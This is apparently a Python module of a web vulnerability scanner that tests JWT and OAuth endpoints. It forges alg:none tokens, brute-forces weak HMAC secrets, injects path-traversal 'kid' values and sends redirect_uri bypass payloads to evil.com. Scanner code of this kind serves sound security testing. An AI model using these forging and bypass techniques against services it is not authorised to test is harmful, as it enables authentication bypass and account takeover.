"""Module 4 — JWT and OAuth Security Tester.

Tests for JWT algorithm confusion, none-algorithm acceptance, weak HMAC
secrets, expiry enforcement, and OAuth flow weaknesses (missing state,
redirect_uri bypass).
"""

from __future__ import annotations

import base64
import hmac
import json
import logging
import re
from typing import Any

from phantomscan.http_client import RobustHTTPClient

logger = logging.getLogger(__name__)

_WEAK_SECRETS = [
    "secret", "password", "123456", "key", "jwt_secret",
    "supersecret", "mysecret", "secret123", "changeme", "change-me",
    "your-256-bit-secret", "your-secret-key", "", "null",
    "undefined", "test", "qwerty", "letmein", "welcome",
    "default", "admin", "token", "jwt", "signing_key",
    "dev-secret", "secret-key", "development", "production",
    "my-secret-key", "123456789", "s3cr3t",
]


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _b64url_decode(s: str) -> bytes:
    rem = len(s) % 4
    if rem:
        s += "=" * (4 - rem)
    return base64.urlsafe_b64decode(s)


class JWTOAuthTester:
    """Test JWT tokens and OAuth flows for known weaknesses."""

    def __init__(self, http: RobustHTTPClient) -> None:
        self.http = http

    async def run(
        self,
        base_url: str,
        observations: list[dict[str, Any]],
        **kwargs: Any,
    ) -> list[dict[str, Any]]:
        findings: list[dict[str, Any]] = []
        target = base_url.rstrip("/")

        # Extract JWT tokens from observations (cookies, headers, bodies)
        tokens = self._extract_jwts(observations)
        auth_tok = kwargs.get("auth_token")
        if auth_tok and isinstance(auth_tok, str) and auth_tok not in tokens:
            tokens.append(auth_tok)
        endpoints = self._guess_jwt_endpoints(target, observations)

        import asyncio

        # Deduplicate passive JWT hygiene/weak-secret checks per token (target endpoint independent)
        tested_token_hygiene: set[str] = set()
        tasks = []
        for token in tokens[:5]:
            do_hygiene = token not in tested_token_hygiene
            tested_token_hygiene.add(token)
            for idx, endpoint in enumerate(endpoints[:3]):
                tasks.append(self._test_jwt(token, endpoint, check_hygiene=(do_hygiene and idx == 0)))
        tasks.append(self._test_oauth(target))
        results = await asyncio.gather(*tasks, return_exceptions=True)
        for r in results:
            if isinstance(r, list):
                findings.extend(r)

        return findings

    # ── JWT Tests ─────────────────────────────────────────────────────────────

    async def _test_jwt(
        self, token: str, endpoint: str, check_hygiene: bool = True
    ) -> list[dict[str, Any]]:
        from phantomscan.modules.waf_detector import is_waf_block_page
        findings: list[dict[str, Any]] = []

        try:
            header, payload, signature = self._decode_jwt(token)
        except Exception:
            return findings

        if not isinstance(header, dict) or not isinstance(payload, dict) or "alg" not in header:
            return findings

        # Check passive token claim hygiene (missing exp)
        if check_hygiene and "exp" not in payload:
            findings.append({
                "id": "JWT-MISSING-EXPIRY",
                "title": "JWT Token Missing Expiration ('exp') Claim",
                "severity": "medium",
                "confidence": "high",
                "category": "jwt",
                "verification_method": "passive_observation",
                "module": "jwt_oauth",
                "target": endpoint,
                "evidence": (
                    f"Decoded JWT payload from {endpoint} omits 'exp' claim; "
                    f"tokens without an expiration live indefinitely unless explicitly revoked."
                ),
                "recommendation": "Include a short-lived 'exp' claim in all JWT tokens and validate it server-side. CWE-613.",
                "references": ["https://cwe.mitre.org/data/definitions/613.html"],
            })

        # Test 2 (offline first): Weak secret brute-force
        weak_findings = self._test_weak_secret(token, header, target=endpoint) if check_hygiene else []
        findings.extend(weak_findings)
        cracked_secret: str | None = None
        if weak_findings:
            m_sec = re.search(r"JWT HMAC secret cracked: '([^']*)'", weak_findings[0].get("evidence", ""))
            if m_sec:
                cracked_secret = m_sec.group(1)

        # Baseline guard: verify endpoint doesn't simply return 404/3xx/WAF/HTML without auth
        requires_auth = True
        try:
            unauth_resp = await self.http.get(endpoint, retries=1)
            unauth_st = getattr(unauth_resp, "status", 0)
            unauth_ct = str(getattr(unauth_resp, "content_type", "") or "").lower()
            unauth_body = unauth_resp.text() if hasattr(unauth_resp, "text") and callable(unauth_resp.text) else ""
            if unauth_st in (301, 302, 303, 307, 308, 404, 405) or unauth_st >= 500:
                requires_auth = False
            elif unauth_st == 200 and "json" not in unauth_ct:
                requires_auth = False
            elif is_waf_block_page(unauth_body, unauth_st, getattr(unauth_resp, "headers", None)):
                requires_auth = False
        except Exception:
            requires_auth = False

        if requires_auth:
            # Test 1: None algorithm
            none_findings = await self._test_none_alg(payload, endpoint)
            findings.extend(none_findings)

            # Test 3: Key ID (kid) path traversal with /dev/null empty HMAC key
            kid_findings = await self._test_kid_injection(header, payload, endpoint)
            findings.extend(kid_findings)

            # Test 4: Expired token acceptance (only with real signature, never alg:none)
            expiry_findings = await self._test_expiry(
                payload, header, endpoint, original_token=token, cracked_secret=cracked_secret
            )
            findings.extend(expiry_findings)

        return findings

    async def _test_none_alg(
        self, payload: dict[str, Any], endpoint: str
    ) -> list[dict[str, Any]]:
        from phantomscan.modules.waf_detector import is_waf_block_page
        findings: list[dict[str, Any]] = []
        for alg in ("none", "None", "NONE", "nOnE"):
            forged = self._forge_jwt({"alg": alg, "typ": "JWT"}, payload, "")
            try:
                response = await self.http.get(
                    endpoint,
                    headers={"Authorization": f"Bearer {forged}"},
                    retries=1,
                )
                if response.status == 200:
                    ct = str(getattr(response, "content_type", "") or "").lower()
                    body_txt = response.text() if hasattr(response, "text") and callable(response.text) else ""
                    if is_waf_block_page(body_txt, response.status, getattr(response, "headers", None)):
                        continue
                    if "html" in ct and "<html" in body_txt[:400].lower():
                        continue
                    if '"error"' in body_txt[:200].lower() or '"unauthorized"' in body_txt[:200].lower():
                        continue
                    findings.append({
                        "id": "JWT-NONE-ALG",
                        "title": "JWT None Algorithm Accepted",
                        "severity": "critical",
                        "confidence": "high",
                        "category": "jwt",
                        "verification_method": "active_confirmation",
                        "module": "jwt_oauth",
                        "target": endpoint,
                        "evidence": (
                            f"Forged JWT with alg:{alg} accepted by "
                            f"{endpoint} (HTTP 200). Signature verification "
                            f"is completely bypassed."
                        ),
                        "recommendation": (
                            "Reject JWTs with 'none' algorithm. Use a strict "
                            "allow-list of signing algorithms (e.g. RS256 only). "
                            "CWE-347."
                        ),
                        "references": ["https://cwe.mitre.org/data/definitions/347.html"],
                    })
                    return findings  # one is enough
            except Exception:
                continue
        return findings

    def _test_weak_secret(
        self, token: str, header: dict[str, Any], target: str = ""
    ) -> list[dict[str, Any]]:
        findings: list[dict[str, Any]] = []
        alg = header.get("alg", "")
        if alg not in ("HS256", "HS384", "HS512"):
            return findings

        parts = token.split(".")
        if len(parts) != 3:
            return findings

        signing_input = f"{parts[0]}.{parts[1]}".encode("ascii")
        target_sig = _b64url_decode(parts[2])

        hash_funcs = {"HS256": "sha256", "HS384": "sha384", "HS512": "sha512"}
        hash_name = hash_funcs.get(alg, "sha256")

        for secret in _WEAK_SECRETS:
            computed = hmac.new(
                secret.encode("utf-8"), signing_input, hash_name
            ).digest()
            if hmac.compare_digest(computed, target_sig):
                findings.append({
                    "id": "JWT-WEAK-SECRET",
                    "title": f"JWT Signed with Weak Secret ('{secret}')",
                    "severity": "critical",
                    "confidence": "high",
                    "category": "jwt",
                    "verification_method": "active_confirmation",
                    "module": "jwt_oauth",
                    "target": target,
                    "evidence": (
                        f"JWT HMAC secret cracked: '{secret}' "
                        f"(algorithm: {alg}). Any party knowing this "
                        f"secret can forge valid tokens."
                    ),
                    "recommendation": (
                        "Use a cryptographically strong random secret "
                        "(≥256 bits). Consider switching to asymmetric "
                        "signing (RS256/ES256). CWE-521."
                    ),
                    "references": ["https://cwe.mitre.org/data/definitions/521.html"],
                })
                return findings
        return findings

    async def _test_kid_injection(
        self, header: dict[str, Any], payload: dict[str, Any], endpoint: str
    ) -> list[dict[str, Any]]:
        """Test for 'kid' header path traversal using /dev/null empty signing key."""
        findings: list[dict[str, Any]] = []
        for kid_payload in ("../../../../../../dev/null", "/dev/null", "../../../../dev/null"):
            forged_hdr = {"alg": "HS256", "typ": "JWT", "kid": kid_payload}
            h_str = _b64url_encode(json.dumps(forged_hdr, separators=(",", ":")).encode())
            p_str = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
            sig = _b64url_encode(hmac.new(b"", f"{h_str}.{p_str}".encode("ascii"), "sha256").digest())
            forged = f"{h_str}.{p_str}.{sig}"
            try:
                response = await self.http.get(
                    endpoint,
                    headers={"Authorization": f"Bearer {forged}"},
                    retries=1,
                )
                if getattr(response, "status", 0) == 200:
                    ct = str(getattr(response, "content_type", "") or "").lower()
                    body_low = response.text().lower() if hasattr(response, "text") and callable(response.text) else ""
                    if ("json" in ct or body_low.strip().startswith("{")) and "error" not in body_low[:80]:
                        findings.append({
                            "id": "JWT-KID-TRAVERSAL",
                            "title": "JWT 'kid' Header Path Traversal Accepted",
                            "severity": "critical",
                            "confidence": "high",
                            "category": "jwt",
                            "verification_method": "active_confirmation",
                            "module": "jwt_oauth",
                            "target": endpoint,
                            "evidence": (
                                f"JWT signed with empty key and kid='{kid_payload}' returned HTTP 200 from {endpoint}."
                            ),
                            "recommendation": (
                                "Sanitize and strictly whitelist 'kid' header values against known key IDs; never resolve filesystem paths directly from 'kid'. CWE-347, CWE-22."
                            ),
                            "references": ["https://cwe.mitre.org/data/definitions/347.html"],
                        })
                        return findings
            except Exception:
                continue
        return findings

    async def _test_expiry(
        self,
        payload: dict[str, Any],
        header: dict[str, Any],
        endpoint: str,
        original_token: str | None = None,
        cracked_secret: str | None = None,
    ) -> list[dict[str, Any]]:
        """Verify JWT expiration enforcement using validly signed tokens (never alg:none)."""
        import time as _time
        findings: list[dict[str, Any]] = []

        test_token: str | None = None
        exp_val = payload.get("exp")
        # Case A: Original observed token is already expired — check if server still accepts it
        if isinstance(exp_val, (int, float)) and exp_val < _time.time() and original_token:
            test_token = original_token
        # Case B: Weak secret was cracked — re-sign an expired token with the real HMAC secret
        elif cracked_secret is not None:
            expired_payload = dict(payload)
            expired_payload["exp"] = 1577836800  # 2020-01-01
            alg = header.get("alg", "HS256")
            if alg not in ("HS256", "HS384", "HS512"):
                alg = "HS256"
            hash_name = {"HS256": "sha256", "HS384": "sha384", "HS512": "sha512"}[alg]
            hdr = {"alg": alg, "typ": "JWT"}
            h_str = _b64url_encode(json.dumps(hdr, separators=(",", ":")).encode())
            p_str = _b64url_encode(json.dumps(expired_payload, separators=(",", ":")).encode())
            sig = _b64url_encode(
                hmac.new(cracked_secret.encode("utf-8"), f"{h_str}.{p_str}".encode("ascii"), hash_name).digest()
            )
            test_token = f"{h_str}.{p_str}.{sig}"

        if not test_token:
            return findings

        try:
            response = await self.http.get(
                endpoint,
                headers={"Authorization": f"Bearer {test_token}"},
                retries=1,
            )
            if getattr(response, "status", 0) == 200:
                findings.append({
                    "id": "JWT-EXPIRY-NOT-ENFORCED",
                    "title": "JWT Expiry Not Enforced",
                    "severity": "high",
                    "confidence": "high",
                    "category": "jwt",
                    "verification_method": "active_confirmation",
                    "module": "jwt_oauth",
                    "target": endpoint,
                    "evidence": (
                        f"Validly signed expired JWT (exp={exp_val or 1577836800}) accepted by {endpoint} with HTTP 200. "
                        f"Sessions may never truly expire."
                    ),
                    "recommendation": (
                        "Validate the 'exp' claim on every request. Reject "
                        "tokens that have expired. CWE-613."
                    ),
                    "references": ["https://cwe.mitre.org/data/definitions/613.html"],
                })
        except Exception:
            pass
        return findings

    # ── OAuth Tests ───────────────────────────────────────────────────────────

    async def _test_oauth(self, target: str) -> list[dict[str, Any]]:
        findings: list[dict[str, Any]] = []
        oauth_paths = [
            "/oauth/authorize", "/auth/authorize", "/oauth2/authorize",
            "/connect/authorize",
        ]

        for path in oauth_paths:
            url = f"{target}{path}"
            try:
                response = await self.http.get(url, retries=1, allow_redirects=False)
                if response.status in (200, 302, 303, 307):
                    # Only flag missing state if an OAuth authorization flow actually issued a code/token without state
                    location = response.headers.get("location", "")
                    loc_low = location.lower()
                    if response.status in (302, 303, 307) and ("code=" in loc_low or "access_token=" in loc_low) and "state=" not in loc_low:
                        findings.append({
                            "id": "OAUTH-NO-STATE",
                            "title": "OAuth Missing State Parameter (CSRF)",
                            "severity": "high",
                            "confidence": "high",
                            "category": "oauth",
                            "verification_method": "passive_observation",
                            "module": "jwt_oauth",
                            "target": url,
                            "evidence": (
                                f"OAuth authorization response from {url} issued code/token without "
                                f"'state' parameter. Location: {location[:200]}"
                            ),
                            "recommendation": (
                                "Include a cryptographically random 'state' "
                                "parameter in OAuth authorization requests and "
                                "validate it on callback. CWE-352."
                            ),
                            "references": ["https://cwe.mitre.org/data/definitions/352.html"],
                        })

                    # Test redirect_uri manipulation
                    redirect_findings = await self._test_redirect_uri(url)
                    findings.extend(redirect_findings)
            except Exception:
                continue
        return findings

    async def _test_redirect_uri(self, oauth_url: str) -> list[dict[str, Any]]:
        from urllib.parse import urlparse
        findings: list[dict[str, Any]] = []
        bypasses = [
            "redirect_uri=https://evil.com",
            "redirect_uri=https://evil.com%40legitimate.com",
            "redirect_uri=https://legitimate.com.evil.com",
            "redirect_uri=https://legitimate.com/callback?next=https://evil.com",
        ]
        for bypass in bypasses:
            test_url = f"{oauth_url}?{bypass}&response_type=code&client_id=test"
            try:
                response = await self.http.get(test_url, retries=1, allow_redirects=False)
                location = response.headers.get("location", "")
                if response.status in (302, 303, 307) and location:
                    loc_host = (urlparse(location).hostname or "").lower()
                    # Confirm redirect actually targets evil.com authority (not echoed in target error/login query param)
                    if loc_host == "evil.com" or loc_host.endswith(".evil.com"):
                        findings.append({
                            "id": "OAUTH-REDIRECT-BYPASS",
                            "title": "OAuth redirect_uri Validation Bypass",
                            "severity": "critical",
                            "confidence": "high",
                            "category": "oauth",
                            "verification_method": "active_confirmation",
                            "module": "jwt_oauth",
                            "target": oauth_url,
                            "evidence": (
                                f"Bypass payload: {bypass}\n"
                                f"Server redirected to: {location[:200]}"
                            ),
                            "recommendation": (
                                "Implement strict redirect_uri validation using "
                                "exact string matching against pre-registered URIs. "
                                "CWE-601."
                            ),
                            "references": ["https://cwe.mitre.org/data/definitions/601.html"],
                        })
                        return findings
            except Exception:
                continue
        return findings

    # ── JWT Utilities ─────────────────────────────────────────────────────────

    @staticmethod
    def _decode_jwt(token: str) -> tuple[dict, dict, str]:
        parts = token.split(".")
        if len(parts) != 3:
            raise ValueError("Not a valid JWT")
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
        return header, payload, parts[2]

    @staticmethod
    def _forge_jwt(
        header: dict[str, Any], payload: dict[str, Any], signature: str
    ) -> str:
        h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
        p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
        return f"{h}.{p}.{signature}"

    @staticmethod
    def _extract_jwts(observations: list[dict[str, Any]]) -> list[str]:
        tokens: set[str] = set()
        jwt_re = re.compile(r"eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]*")

        def scan_val(val: Any) -> None:
            if isinstance(val, str):
                for match in jwt_re.findall(val):
                    tokens.add(match)
            elif isinstance(val, dict):
                for v in val.values():
                    scan_val(v)
            elif isinstance(val, list):
                for item in val:
                    scan_val(item)

        for obs in observations:
            scan_val(obs.get("value"))

        return list(tokens)

    @staticmethod
    def _guess_jwt_endpoints(target: str, observations: list[dict[str, Any]] | None = None) -> list[str]:
        endpoints: list[str] = [
            f"{target}/api/me",
            f"{target}/api/user",
            f"{target}/api/profile",
            f"{target}/api/v1/user",
            f"{target}/rest/user/whoami",
            f"{target}/rest/basket/1",
            f"{target}/dashboard",
        ]

        if observations:
            for obs in observations:
                name = str(obs.get("name", ""))
                val = obs.get("value")
                if "discovered_api" in name and isinstance(val, list):
                    for ep in val:
                        url = ep.get("url") if isinstance(ep, dict) else (ep if isinstance(ep, str) else None)
                        if url and isinstance(url, str) and not url.startswith("#"):
                            full_url = url if url.startswith("http") else f"{target.rstrip('/')}{url}"
                            if any(k in full_url.lower() for k in ("user", "profile", "me", "account", "whoami", "basket", "order", "auth")):
                                if full_url not in endpoints:
                                    endpoints.append(full_url)

        return endpoints
